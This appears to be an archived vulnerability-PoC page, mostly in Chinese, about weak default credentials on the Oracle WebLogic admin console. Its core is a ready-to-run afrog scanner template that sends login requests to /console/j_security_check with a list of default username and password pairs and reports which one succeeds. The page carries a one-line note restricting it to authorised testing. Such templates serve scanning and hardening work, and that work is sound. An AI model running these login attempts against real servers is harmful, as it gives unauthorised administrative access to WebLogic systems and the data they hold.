---
title: 'weblogic-weak-login: WebLogic Weak Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: weblogic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/weblogic-weak-login.yaml
biupoc_url: https://poc.biu.life/ti/cE_oyJP1Y2g_HtXnvZ6P5eb-Z2w6bXgs_5EPgq4JfxeJspSaA51wv-nrBs0vNGWX0tRWHuygTvA
references:
- https://github.com/vulhub/vulhub/blob/master/weblogic/weak_password/README.md
- https://www.acunetix.com/vulnerabilities/web/weblogic-admin-console-weak-credentials/
- https://www.invicti.com/web-application-vulnerabilities/weblogic-admin-console-weak-credentials
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/weblogic/weblogic-weak-login.yaml
- https://www.tenable.com/plugins/was/113138
- https://medium.com/@vinayas23913/how-i-identified-and-exploited-an-oracle-weblogic-server-unauthenticated-remote-code-execution-f082fb95b428
- https://www.ddosi.org/one-fox-v5/
- https://weblogic-wonders.com/recommended-best-practices-securing-weblogic-server/
- https://doyensys.com/blogs/weblogic-security-hardening-best-practices/
- https://github.com/projectdiscovery/nuclei-templates/issues/8699
---

# weblogic-weak-login: WebLogic Weak Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cE_oyJP1Y2g_HtXnvZ6P5eb-Z2w6bXgs_5EPgq4JfxeJspSaA51wv-nrBs0vNGWX0tRWHuygTvA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weblogic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WebLogic default login credentials were discovered.

## PoC

```yaml
id: weblogic-weak-login

info:
  name: WebLogic Weak Login
  author: shadown1ng
  description: |-
    WebLogic default login credentials were discovered.
  severity: high
  verified: true
  tags: weblogic,weak-login
  created: 2023/10/14

set:
  username: "weblogic"
  password-1: "weblogic"
  password-2: "weblogic1"
  password-3: "welcome1"
  password-4: "Oracle@123"
  password-5: "weblogic123"
  username-2: "admin"
  password-22: "12345678"
  password-23: "security"
  username-3: "system"
  password-33: "password"
rules:
  r00:
    request:
      method: HEAD
      path: /console/j_security_check
    expression: |
      response.status == 302  && response.headers['set-cookie'].contains("ADMINCONSOLESESSION")
    stop_if_mismatch: true
  r0:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username}}&j_password={{password-1}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r1:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username}}&j_password={{password-2}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r2:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username}}&j_password={{password-3}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r3:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username}}&j_password={{password-4}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r4:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username}}&j_password={{password-5}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r5:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username-2}}&j_password={{password-22}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r6:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username-2}}&j_password={{password-23}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
  r7:
    request:
      method: POST
      path: /console/j_security_check
      body: j_username={{username-3}}&j_password={{password-33}}&j_character_encoding=UTF-8
    expression: response.status == 302 && !response.headers["location"].icontains("LoginForm.jsp")
    stop_if_match: true
expression: r00() && (r0() || r1() || r2() || r3() || r4() || r5() || r6() || r7())
```

独立文件：[`pocs/2025/2025_weblogic-weak-login-weblogic-weak-login.yaml`](../../pocs/2025/2025_weblogic-weak-login-weblogic-weak-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/weblogic-weak-login.yaml
- https://github.com/vulhub/vulhub/blob/master/weblogic/weak_password/README.md
- https://www.acunetix.com/vulnerabilities/web/weblogic-admin-console-weak-credentials/
- https://www.invicti.com/web-application-vulnerabilities/weblogic-admin-console-weak-credentials
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/weblogic/weblogic-weak-login.yaml
- https://www.tenable.com/plugins/was/113138
- https://medium.com/@vinayas23913/how-i-identified-and-exploited-an-oracle-weblogic-server-unauthenticated-remote-code-execution-f082fb95b428
- https://www.ddosi.org/one-fox-v5/
- https://weblogic-wonders.com/recommended-best-practices-securing-weblogic-server/
- https://doyensys.com/blogs/weblogic-security-hardening-best-practices/
- https://github.com/projectdiscovery/nuclei-templates/issues/8699
